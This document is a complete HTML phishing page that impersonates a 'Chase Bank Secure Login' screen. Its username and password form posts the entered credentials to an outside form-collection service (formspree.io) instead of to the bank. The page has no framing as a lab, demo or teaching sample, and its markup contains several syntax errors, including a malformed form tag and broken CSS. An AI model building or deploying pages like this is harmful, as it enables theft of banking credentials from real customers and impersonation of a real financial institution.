<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale1.0">
    <title>Chase Bank Secure Login</title>
    <style>
        body {
            font-family: Arial, sans-serif;
            background-color: #f4f4f4;
            margin: 0;
            padding: 0;
        }
       container {
            width: 300px;
            margin: 50px auto;
            padding: 20px;
            background-color: #fff;
            box-shadow: 0 0 10px rgba(0, 0, 0, 0.);
        }
        h1 {
            text-align: center;
        }
        .login-form {
            display: flex;
            flex-direction: column;
        }
        .login-form input {
            margin-bottom: 10px;
            padding: 10px;
            border:1px solid #ccc;
            border-radius: 4px;
        }
        .login-form button {
            padding: 10px;
            background-color: #0073e6;
            color: #fff;
            border: none;
            border-radius: 4px            cursor: pointer;
        }
        .login-form button:hover {
            background-color: #005bb5;
        }
    </style>
</head>
<body>
    <div class="container">
        <h1>Chase Bank Secure Login</h1>
        <form="login-form" action="https://formspree.io/f/xknyqnqy" method="POST">
            <input type="text" name="username" placeholder="Username" required>
            <input type="password" name="password" placeholder="Password" required>
 <button type="submit">Login</button>
        </form>
    </div>
</body>
</html>
